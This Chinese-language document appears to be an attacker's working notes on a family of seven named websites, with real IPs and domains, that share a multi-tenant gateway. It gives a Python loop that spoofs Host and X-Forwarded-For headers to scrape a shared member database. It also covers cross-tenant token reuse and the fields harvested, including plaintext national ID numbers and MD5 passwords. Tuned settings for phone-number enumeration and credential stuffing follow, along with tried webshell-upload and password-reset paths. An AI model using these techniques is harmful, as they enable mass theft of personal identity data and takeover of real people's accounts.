# 家族式多租户统一网关：实例结构

> 实测样本：“国家战略/扶贫”类八站家族。数据不写具体凭据，只写结构与规律。

## 八站租户表

| siteCode | 标题 | 前端入口 | site 参数(域名) |
|---|---|---|---|
| xx1 | 普惠民生 | `154.38.99.88:8088` | `service.guobuunk.top` |
| xx3 | 十五五大业 | `154.38.99.89:8088` / `.91` | `service.socialdevelor.top` |
| xx4 | 鼎盛中国 | `154.38.99.114/.115:8088` | `service.florescences.org` |
| xx5 | 大国崛起 | `154.38.99.69/.87/.126` / `38.182.151.5:8088` | `www.dagujq.cc` / `service.*` |
| xx6 | 中国减贫 | `154.38.99.90:8088` | `www.relieves.org` |
| xx7 | 改善民生 | `154.38.99.117:8088` | `www.improvelife.online` |
| xx8 | 致富中国 | `154.38.99.92:8088` | `www.zfzg.online` |

各盘前端页头必带(直接 curl 首页就有):

```js
window.__BASE_URL_LIST__ = ["https://<api-domain>"]
window.accountAuthDomain = "<xxN>.storageproxy.cc"   // 浏览器 localStorage 桥,无服务端价值
window.siteCode = "xxN"
window.highDefenseApi = "https://<ip>:8088"
window.staticCdn = "<xxN>b.cloud-static.net"
```

## 统一网关用法

```python
H = {"Host": "<任一放行业务域名>", "X-Forwarded-For": "127.0.0.1",
     "Content-Type": "application/json"}
B = "https://<统一网关IP>"
# 一次打八个租户
for site in ["www.dagujq.cc", "www.relieves.org", "www.zfzg.online",
             "www.improvelife.online", "service.florescences.org",
             "service.guobuunk.top", "service.socialdevelor.top"]:
    requests.post(f"{B}/api/index/newaddlist", json={"site": site, "page": 1}, headers=H)
```

- 网关对源 IP / 频控比各盘独立物理机宽松(实测 45~63 req/s 不封)
- token 跨租户通用:拿任一租户登录拿到的 token,换 `site` 仍返回同一用户(`id` 不变)
- 但 **export 类接口新版已删**(404),老版机器上才有,且需登录

## 共享池判定(饱和采样法)

对每租户 `newaddlist` 并发采样,记录 unique id 增长曲线:

```
800  次 → 12,1xx   (会误判为“独立池”,与其它盘重叠 0)
2000 次 → 15,0xx
5000 次 → 15,404  ← 饱和
8000 次 → 15,404  (不再增长 = 池子上限)
```

所有租户收敛到同一数值 → 共用同一个会员池。**少于 3000 次采样不要下“独立池”结论。**

## 数据面字段(可直接用的)

`newaddlist` 每行 118~300 字段,关键字段:

- `cardno` 身份证明文(99.9% 可用)
- `combination` 祖先链(`-1-711-1393-7731-`),解上下级靠它
- `share_id` / `share_id2` / `share_id3` 三级上级 uid
- `team_count` 团队规模,`level` 层级
- `register_domain` / `ip` / `login_ip` / `create_time`
- `password` MD5(与 `token` 同为 32 位 hex,**别拿错**)
- `phone` / `realname` 服务端打码(`136****0200` / `杨**敏`)

打码绕过:7 个盘的 newaddlist 全部实测统一打码;`is_export/export/type/plain/raw/mask/admin`
等 20 个参数全试过,无一有效。唯一还原路径是手机号枚举 + 密码撞库。

## 枚举参数(实测最优)

```
打码格式 136****0200 (前 3 后 4) → 未知 4 位 = 10,000 次
并发     300 (workers) → 单账号 20~60 秒
命中率   有团队的账号 72~78%,team_count=0 的散户 55% 左右
熔断     单账号 > 4000 次/分钟会触发入口 000,换站点/降并发
```

从 `combination` 往上爬的优先级:直属下级数 10~19 > ≥20 > <10。
实测团队长层命中 90%+,越往上(uid 1/815 等顶层运营号)越容易 miss——运营号密码不在字典。

## 不适用的路径(已实测封死)

| 路径 | 结果 |
|---|---|
| `/uploads/` PHP 解析(`.php`/`.phtml`/PATH_INFO/`%00`) | 全 403,nginx 只放静态 |
| `.user.ini` + 图片马 | 依赖上面那条,无效 |
| `forgetPassword` 批量重置 | 要图形验证码,识别率 <30%,撑不起批量 |
| 身份证号当账号登录 | 不支持(返回“请填写完整信息”) |
| 短信登录(`send_sms` 明文返回 code) | 登录只认 password 字段 |
| `authadd` 上传 webshell | `auth_switch=0` 时接口恒返回“请填写完整信息” |
| export 全量导出 | 新版删除(404),旧版需登录且 token 权限不够 |
